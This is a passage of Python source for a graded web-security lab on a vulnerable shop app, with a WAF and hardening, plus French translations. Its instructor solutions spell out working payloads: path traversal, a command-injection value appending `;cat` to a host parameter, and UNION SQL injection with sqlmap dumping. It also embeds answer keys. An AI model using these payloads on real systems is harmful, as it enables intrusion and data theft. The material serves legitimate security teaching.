                               description=tr("a cookie-stealing stored XSS is saved in a review"))
        self.add_grade_element(title=no_tr("xss_admin_secret"), max_grade=5, grade_part=part3,
                               grade=5 * int(_norm(q3.get("admin_secret")) == a["admin_secret"]),
                               description=tr("the admin dashboard token, stolen with the cookie"))
        self.add_grade_element(title=no_tr("xss_cookie_flag"), max_grade=2, grade_part=part3,
                               grade=2 * int(_norm(q3.get("cookie_flag")) == "HttpOnly"),
                               description=tr("the cookie flag that stops the theft"))
        self.add_grade_element(title=no_tr("xss_reflected"), max_grade=2, grade_part=part3,
                               grade=2 * int(_norm(q3.get("reflected_param")).lstrip("?") == "q"),
                               description=tr("the reflected-XSS parameter"))

        # ---- part 4: path traversal and command injection ------------------------------------
        part4 = self.add_grade_part(no_tr("part4"), tr("Part 4 — Path traversal and command injection"))
        p4_answers = {"flag": a["traversal_flag"], "cmdi_token": a["cmdi_token"]}
        q4 = self.question_form(
            section=self.section(0), title=tr("Read files and run commands"), hash="5faa891bcdccb6bd",
            description=tr("""
Section @@ref:files@@.

1. `http://{domain}/view.php?page=about.txt` reads a file under `pages/`. Climb out with `../` and read
   `{flag}`; report its contents.
2. `http://{domain}/tools.php?host=127.0.0.1` pings a host. Inject a second command to read `{token}`;
   report its contents.
""").format(domain=DOMAIN, flag=wa.FLAG_FILE, token=wa.TOKEN_FILE)
            + instructor(tr("""
**Solution.** `view.php?page=../../../../../..{flag}` returns **`{fv}`**.
`tools.php?host=127.0.0.1;cat%20{token}` (URL-encoded `;` and space) prints **`{tv}`**.
""").format(flag=wa.FLAG_FILE, token=wa.TOKEN_FILE, fv=a["traversal_flag"], tv=a["cmdi_token"]))
            + tr("""
**Answers.**

- the contents of the traversal file: @@{flag:.+}@@
- the token read by command injection: @@{cmdi_token:.+}@@
"""),
            cheat_answers={"final": p4_answers, "solve_part4": p4_answers},
        )
        self.add_grade_element(title=no_tr("traversal_flag"), max_grade=6, grade_part=part4,
                               grade=6 * int(_norm(q4.get("flag")) == a["traversal_flag"]),
                               description=tr("the file read by path traversal"))
        self.add_grade_element(title=no_tr("cmdi_token"), max_grade=6, grade_part=part4,
                               grade=6 * int(_norm(q4.get("cmdi_token")) == a["cmdi_token"]),
                               description=tr("the token read by command injection"))

        # ---- part 5: ModSecurity + CRS -------------------------------------------------------
        part5 = self.add_grade_part(no_tr("part5"), tr("Part 5 — ModSecurity and the OWASP CRS"))
        engine_on = wa.sec_engine_state(waf_conf) == "On"
        crs_on = wa.crs_included(waf_conf)
        sqli_blocked = wa.modsec_blocked(waf_sqli)
        xss_blocked = wa.modsec_blocked(waf_xss)
        benign_ok = waf_benign.ok
        p5_answers = {"detection_only": "DetectionOnly"}
        self.question_text(
            section=self.section(0), title=tr("Put a WAF in front of the application"), hash="d32d586231f7a409",
            description=tr("""
Section @@ref:waf@@. On `waf`, `http://{waf}/` reverse-proxies to a local copy of Novashop with **no
WAF yet**. Turn it into a WAF:

1. Enable ModSecurity: copy `{recommended}` to `{conf}`, start in `SecRuleEngine DetectionOnly` and
   watch the audit log, then switch to `SecRuleEngine On`. Enable the OWASP CRS (`a2enmod security2`
   loads it on this image). Reload Apache.
2. Check from `attacker` that an SQL injection and an XSS to `http://{waf}/` now get **403**, while the
   home page still returns **200**.
""").format(waf=waf_ip, recommended=wa.MODSEC_RECOMMENDED, conf=wa.MODSEC_CONF)
            + instructor(tr("""
**Solution.** `cp {recommended} {conf}`; `sed -i 's/^SecRuleEngine .*/SecRuleEngine On/' {conf}`;
`a2enmod security2`; `systemctl reload apache2`. The package's `security2.conf` includes the CRS. The
SQLi and XSS probes return 403, the home page 200.
""").format(recommended=wa.MODSEC_RECOMMENDED, conf=wa.MODSEC_CONF)),
        )
        q5 = self.question_form(
            section=self.section(0), title=tr("The deployment mode"), hash="647e57fff78437de",
            description=tr("""
Which `SecRuleEngine` mode logs what it would block **without breaking anything**, so you can deploy a
WAF safely before turning on blocking?
""")
            + instructor(tr("""
**Solution.** `DetectionOnly`: ModSecurity evaluates the rules and logs the matches but lets every
request through, so you tune the exclusions before switching to `On`.
"""))
            + tr("""
**Answer.**

- the mode: @@{detection_only:>On|DetectionOnly|Off}@@
"""),
            cheat_answers={"final": p5_answers, "solve_part5": p5_answers, "solve_part6": p5_answers},
        )
        self.add_grade_element(title=no_tr("waf_engine_on"), max_grade=3, grade_part=part5,
                               grade=3 * int(engine_on), description=tr("SecRuleEngine is On"))
        self.add_grade_element(title=no_tr("waf_crs_included"), max_grade=3, grade_part=part5,
                               grade=3 * int(crs_on and engine_on), description=tr("the OWASP CRS is loaded"))
        self.add_grade_element(title=no_tr("waf_sqli_blocked"), max_grade=4, grade_part=part5,
                               grade=4 * int(sqli_blocked), description=tr("an SQL injection is blocked (403)"))
        self.add_grade_element(title=no_tr("waf_xss_blocked"), max_grade=3, grade_part=part5,
                               grade=3 * int(xss_blocked), description=tr("an XSS is blocked (403)"))
        self.add_grade_element(title=no_tr("waf_benign_passes"), max_grade=3, grade_part=part5,
                               grade=3 * int(benign_ok and sqli_blocked),
                               description=tr("a legitimate request still passes (200)"))
        self.add_grade_element(title=no_tr("waf_detection_only"), max_grade=2, grade_part=part5,
                               grade=2 * int(_norm(q5.get("detection_only")) == "DetectionOnly"),
                               description=tr("the safe deployment mode"))

        # ---- part 6: taming a false positive -------------------------------------------------
        part6 = self.add_grade_part(no_tr("part6"), tr("Part 6 — Taming a false positive"))
        fp_passes = waf_fp.ok
        self.question_text(
            section=self.section(0), title=tr("Let a legitimate request through"), hash="ee9792f1bf81db34",
            description=tr("""
Section @@ref:exclusions@@. A customer searching for the book *{title}* is blocked by the CRS: the
title contains SQL keywords. Through the WAF, `http://{waf}/search.php?q={title}` returns **403**.

1. Find the rule that fired in the audit log (`{audit}`), by its `id`.
2. Add a **narrow exclusion** so that this legitimate search passes, **without** disabling the engine
   or a whole rule category — an SQL injection to `book.php` must still get 403, and an XSS must still
   be blocked.
""").format(title=FP_TITLE, waf=waf_ip, audit=wa.MODSEC_AUDIT_LOG)
            + instructor(tr("""
**Solution.** The audit log names an SQLi rule (`942xxx`). Exclude it for the `q` argument only, in
`REQUEST-900-EXCLUSION-RULES-BEFORE-CRS.conf`:
`SecRuleUpdateTargetById 942100-942999 "!ARGS:q"`, then reload. The legitimate search returns 200;
`book.php?id=0 UNION ...` and `search.php?q=<script>` still return 403.
""")),
        )
        self.add_grade_element(title=no_tr("fp_resolved"), max_grade=8, grade_part=part6,
                               grade=8 * int(fp_passes and sqli_blocked),
                               description=tr("the legitimate search passes and injections are still blocked"))
        self.add_grade_element(title=no_tr("fp_scoped"), max_grade=6, grade_part=part6,
                               grade=6 * int(fp_passes and sqli_blocked and xss_blocked),
                               description=tr("the exclusion is narrow (XSS is still blocked)"))

        # ---- part 7: hardening ---------------------------------------------------------------
        part7 = self.add_grade_part(no_tr("part7"), tr("Part 7 — Security headers and login rate limiting"))
        flags = wa.set_cookie_flags(app_login, wa.COOKIE)
        statuses = wa.parse_status_lines(throttle_out)
        throttled = 429 in statuses
        self.question_text(
            section=self.section(0), title=tr("Harden the application server"), hash="258e47307a1db8eb",
            description=tr("""
Section @@ref:hardening@@. On `app`, with `mod_headers` and a focused ModSecurity rule:

1. Set **Content-Security-Policy**, **X-Frame-Options**, **X-Content-Type-Options: nosniff** and
   **Referrer-Policy** on every response.
2. Add **`HttpOnly`** and **`SameSite`** to the `{cookie}` session cookie
   (`Header edit Set-Cookie ...`).
3. **Rate limit** `POST /login.php` with a focused ModSecurity rule — **without** loading the OWASP
   CRS here (that is `waf`'s job): after a few failures from one address, answer `429`.
""").format(cookie=wa.COOKIE)
            + instructor(tr("""
**Solution.** A `conf-available/security-headers.conf` with the four `Header always set` and
`Header edit Set-Cookie "^(.*)$" "$1; HttpOnly; SameSite=Strict"` (the login returns 200, so the
cookie is in `headers_out` where `edit` reaches it); `a2enmod headers`. For the rate limit, a
`security2.conf` that includes only `/etc/modsecurity/*.conf` (no CRS), `SecDataDir
/var/cache/modsecurity`, and a rule that opens a per-client-address collection with `initcol`, counts
`POST /login.php` with `setvar:ip.logins=+1` and `expirevar:ip.logins=60`, and denies with
`status:429` once the counter passes five; `a2enmod security2`; then **restart** Apache
(ModSecurity makes its collection mutex only at start).
""")),
        )
        self.add_grade_element(title=no_tr("hdr_csp"), max_grade=3, grade_part=part7,
                               grade=3 * int(wa.header_present(app_home, "content-security-policy")),
                               description=tr("Content-Security-Policy is set"))
        self.add_grade_element(title=no_tr("hdr_xfo"), max_grade=2, grade_part=part7,
                               grade=2 * int(wa.header_present(app_home, "x-frame-options")),
                               description=tr("X-Frame-Options is set"))
        self.add_grade_element(title=no_tr("hdr_nosniff"), max_grade=2, grade_part=part7,
                               grade=2 * int(wa.nosniff(app_home)),
                               description=tr("X-Content-Type-Options is nosniff"))
        self.add_grade_element(title=no_tr("hdr_referrer"), max_grade=1, grade_part=part7,
                               grade=1 * int(wa.header_present(app_home, "referrer-policy")),
                               description=tr("Referrer-Policy is set"))
        self.add_grade_element(title=no_tr("cookie_httponly"), max_grade=3, grade_part=part7,
                               grade=3 * int(flags["httponly"]),
                               description=tr("the session cookie is HttpOnly"))
        self.add_grade_element(title=no_tr("cookie_samesite"), max_grade=2, grade_part=part7,
                               grade=2 * int(flags["samesite"]),
                               description=tr("the session cookie is SameSite"))
        self.add_grade_element(title=no_tr("login_rate_limit"), max_grade=3, grade_part=part7,
                               grade=3 * int(throttled),
                               description=tr("the login is rate limited (429)"))

        # ---- bonus: fix the code -------------------------------------------------------------
        bonus = self.add_grade_part(no_tr("bonus_fix"), tr("Bonus — Fix the code"))
        book_alive = str(d.books[0][1]) in (book_one.body or "")
        prepared = "prepare(" in (book_src or "") and "WHERE id = ?" in (book_src or "") \
            and 'WHERE id = " . $id' not in (book_src or "")
        no_leak = a["api_key"] not in (book_inject.body or "")
        self.question_text(
            section=self.section(0), title=tr("Close the SQL injection in the code"), hash="a10025490cf1d0cb",
            description=tr("""
Section @@ref:fix@@. On `app`, rewrite `book.php` so its query uses a **prepared statement**
(`$db->prepare('... WHERE id = ?')->execute([$id])`). After the fix the UNION injection of part 2
returns nothing, while `book.php?id=1` still shows the book.
""")
            + instructor(tr("""
**Solution.** Replace the concatenation with `db()->prepare('SELECT id, title, author, price FROM
books WHERE id = ?')->execute([$id])`. `book.php?id=1` still shows *{title}*; the UNION injection no
longer leaks `{api}`.
""").format(title=d.books[0][1], api=a["api_key"])),
        )
        self.add_grade_element(title=no_tr("bonus_prepared"), max_grade=6, grade_part=bonus, bonus=True,
                               grade=6 * int(book_alive and prepared and no_leak),
                               description=tr("book.php uses a prepared statement (no longer injectable)"))


# ---------------------------------------------------------------------------
# small helpers used by the grade and the session sheet
# ---------------------------------------------------------------------------


def _url(value):
    from urllib.parse import quote
    return quote(str(value))


def _norm(value):
    return (value or "").strip()


def app_fmt(ns, machine):
    return str(ns.ip(machine))


_TRANSLATIONS = {'fr': {
    'Web application security: attacks and a WAF':
        'Sécurité des applications web : attaques et WAF',
    'Part 1: solution (the reconnaissance form)':
        'Partie 1 : solution (le formulaire de reconnaissance)',
    'Part 2: solution (the SQL injection form)':
        "Partie 2 : solution (le formulaire d'injection SQL)",
    'Part 3: solution (the stored XSS and the form)':
        'Partie 3 : solution (le XSS stocké et le formulaire)',
    'Part 4: solution (the traversal and command-injection form)':
        "Partie 4 : solution (le formulaire de traversée et d'injection de commande)",
    'Part 5: solution (ModSecurity and the OWASP CRS on waf)':
        'Partie 5 : solution (ModSecurity et le CRS OWASP sur waf)',
    'Part 6: solution (the narrow exclusion on waf, CRS kept on)':
        "Partie 6 : solution (l'exclusion ciblée sur waf, le CRS laissé actif)",
    'Part 7: solution (security headers, cookie flags, login rate limit)':
        'Partie 7 : solution (en-têtes de sécurité, attributs du cookie, limitation des connexions)',
    'Bonus: solution (book.php with a prepared statement)':
        'Bonus : solution (book.php avec une requête préparée)',
    'Reference solution: every part and the bonus, forms filled.':
        'Solution de référence : toutes les parties et le bonus, formulaires remplis.',
    """
A WAF buys time; the real fix is in the application. The SQL injection of `book.php` closes when the
query uses a **prepared statement** (`$db->prepare('... WHERE id = ?')->execute([$id])`): the value is
bound apart from the SQL and cannot change it. After the fix the same injection returns nothing.
""":
        """
Un WAF fait gagner du temps ; la vraie correction est dans l'application. L'injection SQL de `book.php`
se ferme quand la requête utilise une **requête préparée**
(`$db->prepare('... WHERE id = ?')->execute([$id])`) : la valeur est liée à part du SQL et ne peut pas
le modifier. Après la correction, la même injection ne renvoie rien.
""",
    'Part 1 — Reconnaissance':
        'Partie 1 — Reconnaissance',
    'Part 2 — SQL injection':
        'Partie 2 — Injection SQL',
    'Part 3 — Cross-site scripting and cookie theft':
        'Partie 3 — Cross-site scripting et vol de cookie',
    'Part 4 — Path traversal and command injection':
        'Partie 4 — Traversée de chemin et injection de commande',
    'Part 5 — ModSecurity and the OWASP CRS':
        'Partie 5 — ModSecurity et le CRS OWASP',
    'Part 6 — Taming a false positive':
        'Partie 6 — Maîtriser un faux positif',
    'Part 7 — Security headers and login rate limiting':
        'Partie 7 — En-têtes de sécurité et limitation des connexions',
    'Bonus — Fix the code':
        'Bonus — Corriger le code',
    'How the lab works':
        'Comment se déroule le TP',
    'Map the application':
        "Cartographier l'application",
    'the application version':
        "la version de l'application",
    'the hidden path in robots.txt':
        'le chemin caché dans robots.txt',
    'the database password from the backup':
        'le mot de passe de la base issu de la sauvegarde',
    'the file revealed by the directory listing':
        'le fichier révélé par le listage du répertoire',
    'Extract a secret with SQL injection':
        'Extraire un secret par injection SQL',
    'the number of columns':
        'le nombre de colonnes',
    'the table that holds the secrets':
        'la table qui contient les secrets',
    'the extracted API key':
        "la clé d'API extraite",
    "Steal the administrator's session":
        "Voler la session de l'administrateur",
    'a cookie-stealing stored XSS is saved in a review':
        'un XSS stocké voleur de cookie est enregistré dans un avis',
    'the admin dashboard token, stolen with the cookie':
        "le jeton du tableau de bord d'administration, volé avec le cookie",
    'the cookie flag that stops the theft':
        "l'attribut de cookie qui arrête le vol",
    'the reflected-XSS parameter':
        'le paramètre de XSS réfléchi',
    'Read files and run commands':
        'Lire des fichiers et exécuter des commandes',
    'the file read by path traversal':
        'le fichier lu par traversée de chemin',
    'the token read by command injection':
        'le jeton lu par injection de commande',
    'Put a WAF in front of the application':
        "Mettre un WAF devant l'application",
    'The deployment mode':
        'Le mode de déploiement',
    'SecRuleEngine is On':
        'SecRuleEngine est sur On',
    'the OWASP CRS is loaded':
        'le CRS OWASP est chargé',
    'an SQL injection is blocked (403)':
        'une injection SQL est bloquée (403)',
    'an XSS is blocked (403)':
        'un XSS est bloqué (403)',
    'a legitimate request still passes (200)':
        'une requête légitime passe toujours (200)',
    'the safe deployment mode':
        'le mode de déploiement sûr',
    'Let a legitimate request through':
        'Laisser passer une requête légitime',
    'the legitimate search passes and injections are still blocked':
        'la recherche légitime passe et les injections sont encore bloquées',
    'the exclusion is narrow (XSS is still blocked)':
        "l'exclusion est ciblée (le XSS est encore bloqué)",
    'Harden the application server':
        'Durcir le serveur applicatif',
    'Content-Security-Policy is set':
        'Content-Security-Policy est posé',
    'X-Frame-Options is set':
        'X-Frame-Options est posé',
    'X-Content-Type-Options is nosniff':
        'X-Content-Type-Options vaut nosniff',
    'Referrer-Policy is set':
        'Referrer-Policy est posé',
    'the session cookie is HttpOnly':
        'le cookie de session est HttpOnly',
    'the session cookie is SameSite':
        'le cookie de session est SameSite',
    'the login is rate limited (429)':
        'la connexion est limitée en débit (429)',
    'Close the SQL injection in the code':
        "Fermer l'injection SQL dans le code",
    'book.php uses a prepared statement (no longer injectable)':
        "book.php utilise une requête préparée (n'est plus injectable)",
    """
Response headers defend the client: **Content-Security-Policy** (what the page may load, blunts XSS),
**X-Frame-Options** (no framing: clickjacking), **X-Content-Type-Options: nosniff**, **Referrer-Policy**.
Session cookies should carry **`HttpOnly`** (JavaScript cannot read them — section @@ref:xss@@) and
**`SameSite`** (not sent cross-site: CSRF). Apache sets them with `mod_headers`
(`Header always set ...`, `Header always edit Set-Cookie ...`). Finally, a login endpoint should be
**rate limited** so that a stolen-password guesser is slowed to a crawl.
""":
        """
Les en-têtes de réponse défendent le client : **Content-Security-Policy** (ce que la page peut charger,
émousse le XSS), **X-Frame-Options** (pas de cadrage : clickjacking), **X-Content-Type-Options: nosniff**,
**Referrer-Policy**. Les cookies de session devraient porter **`HttpOnly`** (JavaScript ne peut pas les
lire — section @@ref:xss@@) et **`SameSite`** (non envoyé en inter-site : CSRF). Apache les pose avec
`mod_headers` (`Header always set ...`, `Header always edit Set-Cookie ...`). Enfin, un point d'entrée
de connexion devrait être **limité en débit** pour qu'un devineur de mots de passe volés soit réduit au
pas.
""",
    'Fixing the code':
        'Corriger le code',
    """
**Answers.**

- application version: @@{version:.+}@@
- hidden path in robots.txt (without the slashes): @@{robots_path:.+}@@
- database password from the backup: @@{db_password:.+}@@
- file revealed by the directory listing: @@{listing_file:.+}@@
""":
        """
**Réponses.**

- version de l'application : @@{version:.+}@@
- chemin caché dans robots.txt (sans les barres obliques) : @@{robots_path:.+}@@
- mot de passe de la base de données issu de la sauvegarde : @@{db_password:.+}@@
- fichier révélé par le listage du répertoire : @@{listing_file:.+}@@
""",
    """
**Answers.**

- number of columns: @@{columns:[0-9]+}@@
- the table that holds the secrets: @@{secret_table:>books|users|comments|sessions|secrets}@@
- the extracted API key: @@{api_key:.+}@@
""":
        """
**Réponses.**

- nombre de colonnes : @@{columns:[0-9]+}@@
- la table qui contient les secrets : @@{secret_table:>books|users|comments|sessions|secrets}@@
- la clé d'API extraite : @@{api_key:.+}@@
""",
    """
**Answers.**

- the admin dashboard token: @@{admin_secret:.+}@@
- the cookie flag that would stop the theft: @@{cookie_flag:>HttpOnly|Secure|SameSite|Domain}@@
- the reflected-XSS parameter of search.php: @@{reflected_param:.+}@@
""":
        """
**Réponses.**

- le jeton du tableau de bord d'administration : @@{admin_secret:.+}@@
- l'attribut de cookie qui arrêterait le vol : @@{cookie_flag:>HttpOnly|Secure|SameSite|Domain}@@
- le paramètre de XSS réfléchi de search.php : @@{reflected_param:.+}@@
""",
    """
**Answers.**

- the contents of the traversal file: @@{flag:.+}@@
- the token read by command injection: @@{cmdi_token:.+}@@
""":
        """
**Réponses.**

- le contenu du fichier de traversée : @@{flag:.+}@@
- le jeton lu par injection de commande : @@{cmdi_token:.+}@@
""",
    """
**Answer.**

- the mode: @@{detection_only:>On|DetectionOnly|Off}@@
""":
        """
**Réponse.**

- le mode : @@{detection_only:>On|DetectionOnly|Off}@@
""",
    """
Section @@ref:fix@@. On `app`, rewrite `book.php` so its query uses a **prepared statement**
(`$db->prepare('... WHERE id = ?')->execute([$id])`). After the fix the UNION injection of part 2
returns nothing, while `book.php?id=1` still shows the book.
""":
        """
Section @@ref:fix@@. Sur `app`, réécrivez `book.php` pour que sa requête utilise une **requête
préparée** (`$db->prepare('... WHERE id = ?')->execute([$id])`). Après la correction, l'injection UNION
de la partie 2 ne renvoie rien, tandis que `book.php?id=1` affiche encore le livre.
""",
    """
Which `SecRuleEngine` mode logs what it would block **without breaking anything**, so you can deploy a
WAF safely before turning on blocking?
""":
        """
Quel mode `SecRuleEngine` journalise ce qu'il bloquerait **sans rien casser**, pour déployer un WAF
sûrement avant d'activer le blocage ?
""",
    """
**Solution.** The audit log names an SQLi rule (`942xxx`). Exclude it for the `q` argument only, in
`REQUEST-900-EXCLUSION-RULES-BEFORE-CRS.conf`:
`SecRuleUpdateTargetById 942100-942999 "!ARGS:q"`, then reload. The legitimate search returns 200;
`book.php?id=0 UNION ...` and `search.php?q=<script>` still return 403.
""":
        """
**Solution.** Le journal d'audit nomme une règle d'injection SQL (`942xxx`). Excluez-la pour le seul
argument `q`, dans `REQUEST-900-EXCLUSION-RULES-BEFORE-CRS.conf` :
`SecRuleUpdateTargetById 942100-942999 "!ARGS:q"`, puis rechargez. La recherche légitime renvoie 200 ;
`book.php?id=0 UNION ...` et `search.php?q=<script>` renvoient encore 403.
""",
    """
**Solution.** A `conf-available/security-headers.conf` with the four `Header always set` and
`Header edit Set-Cookie "^(.*)$" "$1; HttpOnly; SameSite=Strict"` (the login returns 200, so the
cookie is in `headers_out` where `edit` reaches it); `a2enmod headers`. For the rate limit, a
`security2.conf` that includes only `/etc/modsecurity/*.conf` (no CRS), `SecDataDir
/var/cache/modsecurity`, and a rule that opens a per-client-address collection with `initcol`, counts
`POST /login.php` with `setvar:ip.logins=+1` and `expirevar:ip.logins=60`, and denies with
`status:429` once the counter passes five; `a2enmod security2`; then **restart** Apache
(ModSecurity makes its collection mutex only at start).
""":
        """
**Solution.** Un `conf-available/security-headers.conf` avec les quatre `Header always set` et
`Header edit Set-Cookie "^(.*)$" "$1; HttpOnly; SameSite=Strict"` (la connexion renvoie 200, donc le
cookie est dans `headers_out` où `edit` l'atteint) ; `a2enmod headers`. Pour la limitation, un
`security2.conf` qui n'inclut que `/etc/modsecurity/*.conf` (pas de CRS), `SecDataDir
/var/cache/modsecurity`, et une règle qui ouvre une collection par adresse cliente avec `initcol`,
compte `POST /login.php` avec `setvar:ip.logins=+1` et `expirevar:ip.logins=60`, et refuse avec
`status:429` dès que le compteur dépasse cinq ; `a2enmod security2` ; puis **redémarrez** Apache
(ModSecurity ne crée son mutex de collection qu'au démarrage).
""",
    """
A generic rule set sometimes blocks a legitimate request (a book title that contains `SELECT`, a
message with SQL-looking text): a **false positive**. The audit log (`SecAuditLog`) names the rule that
fired by its `id`. The cure is a **narrow exclusion** — remove that one rule for that one parameter
(`SecRuleUpdateTargetById <id> "!ARGS:q"`), never turn the engine off or drop a whole category, which
would reopen the attacks.
""":
        """
Un jeu de règles générique bloque parfois une requête légitime (un titre de livre qui contient
`SELECT`, un message au texte d'allure SQL) : un **faux positif**. Le journal d'audit (`SecAuditLog`)
nomme la règle qui a déclenché par son `id`. Le remède est une **exclusion ciblée** — retirer cette
seule règle pour ce seul paramètre (`SecRuleUpdateTargetById <id> "!ARGS:q"`), jamais désactiver le
moteur ni abandonner toute une catégorie, ce qui rouvrirait les attaques.
""",
    'Hardening: headers, cookies, rate limiting':
        'Durcissement : en-têtes, cookies, limitation de débit',
    """
Read the **Information** tab first: it is the course. The machines of **your** instance:

| machine | address | role |
|---------|---------|------|
| `attacker` | {attacker} | your station: `curl`, `sqlmap`, `firefox-esr`, `python3` (shown on your screen) |
| `app` | {app} | the Novashop application (`http://{domain}/`), no WAF — parts 1 to 4, 7, bonus |
| `waf` | {waf} | the WAF front end (`http://{waf}/`) in front of a copy — parts 5 and 6 |

`shop.test` resolves to `app`; the WAF front end is at `{waf}`. Reach a host whatever its name with
`curl --connect-to ::<address>: http://{domain}/...`. Parts 1 to 4 are graded on the values you find
and type in the forms; parts 5 to 7 and the bonus on what the grader's hidden client observes.

You have a shell on every visible machine, but the point is to attack `app` over HTTP from `attacker`.
""":
        """
Lisez d'abord l'onglet **Information** : c'est le cours. Les machines de **votre** instance :

| machine | adresse | rôle |
|---------|---------|------|
| `attacker` | {attacker} | votre poste : `curl`, `sqlmap`, `firefox-esr`, `python3` (affiché sur votre écran) |
| `app` | {app} | l'application Novashop (`http://{domain}/`), sans WAF — parties 1 à 4, 7, bonus |
| `waf` | {waf} | la façade WAF (`http://{waf}/`) devant une copie — parties 5 et 6 |

`shop.test` pointe vers `app` ; la façade WAF est à `{waf}`. Atteignez un hôte quel que soit son nom
avec `curl --connect-to ::<adresse>: http://{domain}/...`. Les parties 1 à 4 sont notées sur les
valeurs que vous trouvez et saisissez dans les formulaires ; les parties 5 à 7 et le bonus sur ce
qu'observe le client caché du correcteur.

Vous avez un shell sur chaque machine visible, mais le but est d'attaquer `app` par HTTP depuis
`attacker`.
""",
    """
Section @@ref:waf@@. On `waf`, `http://{waf}/` reverse-proxies to a local copy of Novashop with **no
WAF yet**. Turn it into a WAF:

1. Enable ModSecurity: copy `{recommended}` to `{conf}`, start in `SecRuleEngine DetectionOnly` and
   watch the audit log, then switch to `SecRuleEngine On`. Enable the OWASP CRS (`a2enmod security2`
   loads it on this image). Reload Apache.
2. Check from `attacker` that an SQL injection and an XSS to `http://{waf}/` now get **403**, while the
   home page still returns **200**.
""":
        """
Section @@ref:waf@@. Sur `waf`, `http://{waf}/` relaie en proxy inverse vers une copie locale de
Novashop **sans WAF pour l'instant**. Transformez-le en WAF :

1. Activez ModSecurity : copiez `{recommended}` vers `{conf}`, démarrez en `SecRuleEngine DetectionOnly`
   et surveillez le journal d'audit, puis passez à `SecRuleEngine On`. Activez le CRS OWASP
   (`a2enmod security2` le charge sur cette image). Rechargez Apache.
2. Vérifiez depuis `attacker` qu'une injection SQL et un XSS vers `http://{waf}/` reçoivent maintenant
   **403**, tandis que la page d'accueil renvoie toujours **200**.
""",
    """
**Solution.** `DetectionOnly`: ModSecurity evaluates the rules and logs the matches but lets every
request through, so you tune the exclusions before switching to `On`.
""":
        """
**Solution.** `DetectionOnly` : ModSecurity évalue les règles et journalise les correspondances mais
laisse passer toutes les requêtes, de sorte que vous ajustez les exclusions avant de passer à `On`.
""",
    """
Section @@ref:exclusions@@. A customer searching for the book *{title}* is blocked by the CRS: the
title contains SQL keywords. Through the WAF, `http://{waf}/search.php?q={title}` returns **403**.

1. Find the rule that fired in the audit log (`{audit}`), by its `id`.
2. Add a **narrow exclusion** so that this legitimate search passes, **without** disabling the engine
   or a whole rule category — an SQL injection to `book.php` must still get 403, and an XSS must still
   be blocked.
""":
        """
Section @@ref:exclusions@@. Un client qui cherche le livre *{title}* est bloqué par le CRS : le titre
contient des mots-clés SQL. À travers le WAF, `http://{waf}/search.php?q={title}` renvoie **403**.

1. Trouvez la règle qui a déclenché dans le journal d'audit (`{audit}`), par son `id`.
2. Ajoutez une **exclusion ciblée** pour que cette recherche légitime passe, **sans** désactiver le
   moteur ni toute une catégorie de règles — une injection SQL vers `book.php` doit encore recevoir
   403, et un XSS doit encore être bloqué.
""",
    """
Section @@ref:hardening@@. On `app`, with `mod_headers` and a focused ModSecurity rule:

1. Set **Content-Security-Policy**, **X-Frame-Options**, **X-Content-Type-Options: nosniff** and
   **Referrer-Policy** on every response.
2. Add **`HttpOnly`** and **`SameSite`** to the `{cookie}` session cookie
   (`Header edit Set-Cookie ...`).
3. **Rate limit** `POST /login.php` with a focused ModSecurity rule — **without** loading the OWASP
   CRS here (that is `waf`'s job): after a few failures from one address, answer `429`.
""":
        """
Section @@ref:hardening@@. Sur `app`, avec `mod_headers` et une règle ModSecurity ciblée :

1. Posez **Content-Security-Policy**, **X-Frame-Options**, **X-Content-Type-Options: nosniff** et
   **Referrer-Policy** sur chaque réponse.
2. Ajoutez **`HttpOnly`** et **`SameSite`** au cookie de session `{cookie}`
   (`Header edit Set-Cookie ...`).
3. **Limitez en débit** `POST /login.php` avec une règle ModSecurity ciblée — **sans** charger le CRS
   OWASP ici (c'est le rôle de `waf`) : après quelques échecs depuis une même adresse, répondez `429`.
""",
    """
**For the instructor.** `app` runs the vulnerable application with per-instance secrets; `waf` runs a
copy behind a ModSecurity reverse proxy with **different** secrets. The hidden `victim` browses the
reviews page as admin with `firefox-esr --headless`, so a stored cookie-stealing XSS fires; the hidden
`probe` is the grader's client. The `solve_*` states apply each part (`solve_part5`/`6` build the WAF,
`solve_part7` the hardening, `solve_bonus_fix` the prepared statement) and `final` applies them all.
The grader reads the stored review, replays the attacks and legitimate requests through the WAF, logs
in once to read the `Set-Cookie` flags, fires eight logins to see the rate limit, and checks `book.php`
is no longer injectable. The forms hold the drawn secrets (API key `{api}`, admin token `{token}`).
""":
        """
**Pour l'enseignant.** `app` fait tourner l'application vulnérable avec des secrets propres à
l'instance ; `waf` fait tourner une copie derrière un proxy inverse ModSecurity avec des secrets
**différents**. La `victim` cachée parcourt la page des avis en tant qu'administrateur avec
`firefox-esr --headless`, de sorte qu'un XSS stocké voleur de cookie se déclenche ; la `probe` cachée
est le client du correcteur. Les états `solve_*` appliquent chaque partie (`solve_part5`/`6` construisent
le WAF, `solve_part7` le durcissement, `solve_bonus_fix` la requête préparée) et `final` les applique
toutes. Le correcteur lit l'avis stocké, rejoue les attaques et des requêtes légitimes à travers le
WAF, se connecte une fois pour lire les attributs de `Set-Cookie`, lance huit connexions pour voir la
limitation, et vérifie que `book.php` n'est plus injectable. Les formulaires contiennent les secrets
tirés (clé d'API `{api}`, jeton d'administration `{token}`).
""",
    """
Section @@ref:recon@@. From `attacker`, explore `http://{domain}/` on `app`.

1. Read the response headers and the home page source; find the **application version**.
2. Read `http://{domain}/robots.txt`; find the **hidden path** it disallows (besides `/uploads/`).
3. The previous developer left a **backup of the configuration** in the web root; read it and find the
   **database password**.
4. One directory has listing turned on; browse it and name the **file** it reveals.
""":
        """
Section @@ref:recon@@. Depuis `attacker`, explorez `http://{domain}/` sur `app`.

1. Lisez les en-têtes de réponse et la source de la page d'accueil ; trouvez la **version de
   l'application**.
2. Lisez `http://{domain}/robots.txt` ; trouvez le **chemin caché** qu'il interdit (outre `/uploads/`).
3. Le développeur précédent a laissé une **sauvegarde de la configuration** dans la racine web ;
   lisez-la et trouvez le **mot de passe de la base de données**.
4. Un répertoire a le listage activé ; parcourez-le et nommez le **fichier** qu'il révèle.
""",
    """
Section @@ref:sqli@@. `http://{domain}/book.php?id=1` builds its query from `id` by concatenation.

1. Find the **number of columns** the query returns (`ORDER BY n`).
2. The database holds a table of secrets; name it (`UNION SELECT ... FROM information_schema.tables`).
3. Extract the **API key** stored there (by hand, then confirm with `sqlmap -u
   "http://{domain}/book.php?id=1" --dump`).
""":
        """
Section @@ref:sqli@@. `http://{domain}/book.php?id=1` bâtit sa requête à partir de `id` par
concaténation.

1. Trouvez le **nombre de colonnes** que la requête renvoie (`ORDER BY n`).
